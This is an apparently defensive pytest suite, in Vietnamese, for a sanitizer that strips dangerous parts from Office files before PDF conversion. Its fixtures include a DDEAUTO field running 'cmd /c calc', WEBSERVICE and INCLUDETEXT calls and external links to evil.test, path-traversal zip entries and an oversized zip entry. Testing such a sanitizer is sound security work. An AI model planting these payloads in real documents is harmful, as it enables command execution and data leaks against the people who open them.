"""Word, Excel thành trang: làm sạch tệp lạ, ghép đoạn với trang, quyền và lỗi. Chuyển thật bằng LibreOffice kiểm ở scripts/qa."""
import zipfile
from io import BytesIO

import pytest

from app.ingestion import office_pdf
from app.storage import source_files

SID = "src_0123456789abcdef"


def make(files):
    buf = BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        for n, b in files.items():
            z.writestr(n, b)
    return buf.getvalue()


def read(data):
    with zipfile.ZipFile(BytesIO(data)) as z:
        return {n: z.read(n).decode() for n in z.namelist()}


@pytest.fixture(autouse=True)
def folder(tmp_path, monkeypatch):
    monkeypatch.setenv("SOURCE_FILES_DIR", str(tmp_path / "f"))


def test_bo_lien_ket_ra_ngoai_giu_lien_ket_chu():
    rel = '<Relationship Id="r{}" Type="http://x/{}" Target="http://evil.test/a" TargetMode="External"/>'
    out = read(office_pdf.clean_office(make({"word/_rels/document.xml.rels": rel.format(1, "image") + rel.format(2, "hyperlink") + rel.format(3, "attachedTemplate")
                                             + '<Relationship Id="r4" Type="http://x/image" Target="media/a.png"/>'})))["word/_rels/document.xml.rels"]
    assert "r1" not in out and "r3" not in out and "r2" in out and "r4" in out


def test_bo_cong_thuc_giu_gia_tri():
    out = read(office_pdf.clean_office(make({"xl/worksheets/sheet1.xml": '<c r="A1"><f>WEBSERVICE("http://evil.test")</f><v>5</v></c><c><f t="shared"/><v>7</v></c>'})))
    assert out["xl/worksheets/sheet1.xml"] == '<c r="A1"><v>5</v></c><c><v>7</v></c>'


def test_bo_macro_ole_va_truong_tu_dong():
    out = read(office_pdf.clean_office(make({"word/vbaProject.bin": "x", "word/embeddings/o.bin": "x", "xl/externalLinks/e.xml": "x", "word/activeX/a.xml": "x",
                                             "word/document.xml": '<w:instrText xml:space="preserve"> DDEAUTO cmd "/c calc" </w:instrText><w:fldSimple w:instr="INCLUDETEXT http://evil.test"/><w:t>LINK trong câu chữ</w:t>'})))
    assert list(out) == ["word/document.xml"] and "DDEAUTO" not in out["word/document.xml"] and "INCLUDETEXT" not in out["word/document.xml"]
    assert "LINK trong câu chữ" in out["word/document.xml"]


def test_chan_duong_dan_va_bom_nen(monkeypatch):
    assert list(read(office_pdf.clean_office(make({"../a.xml": "x", "/b.xml": "x", "word/c.xml": "ok"})))) == ["word/c.xml"]
    monkeypatch.setattr(office_pdf, "MAX_OFFICE_UNZIPPED_BYTES", 1000)
    with pytest.raises(ValueError):
        office_pdf.clean_office(make({"word/a.xml": "0" * 5000}))
    monkeypatch.setattr(office_pdf, "MAX_OFFICE_ZIP_ENTRIES", 1)
    with pytest.raises(ValueError):
        office_pdf.clean_office(make({"a": "1", "b": "2"}))


def test_ghep_doan_voi_trang():
    pages = ["Chương một nói về phạm vi áp dụng của quy chế này", "Chương hai nói về quyền và nghĩa vụ người lao động", "Chương ba nói về kỷ luật lao động và khen thưởng"]
    chunks = ["# Chương một\nnói về phạm vi áp dụng của quy chế", "Chương hai nói về quyền và nghĩa vụ", "đoạn không có ở trang nào cả trong tệp này", "Chương ba nói về kỷ luật lao động"]
    assert office_pdf.match_pages(chunks, pages) == [1, 2, 2, 3]
    assert office_pdf.match_pages(["x"], pages) == [1] and office_pdf.match_pages([], pages) == []


def test_moi_truong_khong_lo_bi_mat(monkeypatch):
    monkeypatch.setenv("DATABASE_URL", "postgres://bi-mat")
    monkeypatch.setenv("APP_SECRET", "x")
    env = office_pdf._env("/tmp/h")
    assert "DATABASE_URL" not in env and "APP_SECRET" not in env and env["https_proxy"] == "http://127.0.0.1:9"


def test_chuyen_duoc_va_xem_duoc(monkeypatch):
    source_files.save(SID, "a.docx", b"PK")
    monkeypatch.setattr(office_pdf, "to_pdf", lambda d, s: b"%PDF")
    monkeypatch.setattr(office_pdf, "page_texts", lambda d: ["một hai ba bốn năm sáu", "bảy tám chín mười mười một"])
    assert source_files.view(SID) is None
    source_files.make_view(SID, ["bảy tám chín mười mười một"])
    assert source_files.view(SID).name == "view.pdf" and source_files.view_info(SID) == {"pages": 2, "of": [2]}
    source_files.save(SID, "a.docx", b"PK2")
    assert source_files.view(SID) is None and source_files.view_info(SID) == {}, "tệp mới thì bỏ bản xem cũ"


def test_khong_chuyen_duoc_thi_ghi_lai_khong_thu_mai(monkeypatch):
    source_files.save(SID, "a.docx", b"PK")
    monkeypatch.setattr(office_pdf, "to_pdf", lambda d, s: (_ for _ in ()).throw(RuntimeError("x")))
    source_files.make_view(SID, ["a"])
    assert source_files.view(SID) is None and source_files.view_info(SID) == {"failed": "RuntimeError"}


def test_bi_xoa_trong_luc_chuyen_thi_khong_de_lai_tep(monkeypatch):
    source_files.save(SID, "a.docx", b"PK")
    folder = source_files.find(SID).parent

    def gone(_d, _s):
        source_files.remove([SID])
        return b"%PDF"
    monkeypatch.setattr(office_pdf, "to_pdf", gone)
    monkeypatch.setattr(office_pdf, "page_texts", lambda d: ["x"])
    source_files.make_view(SID, ["x"])
    assert not folder.exists()


def test_may_khong_co_libreoffice(monkeypatch):
    monkeypatch.setenv("SOFFICE_CMD", "/khong/co")
    assert office_pdf.soffice() is None
    with pytest.raises(RuntimeError):
        office_pdf.to_pdf(b"PK", ".docx")


def test_moi_tai_lieu_chi_chay_mot_lan():
    from threading import Event
    go, n = Event(), []
    for _ in range(5):
        office_pdf.schedule("x", lambda: (n.append(1), go.wait(5)))
    go.set()
    assert n == [1]
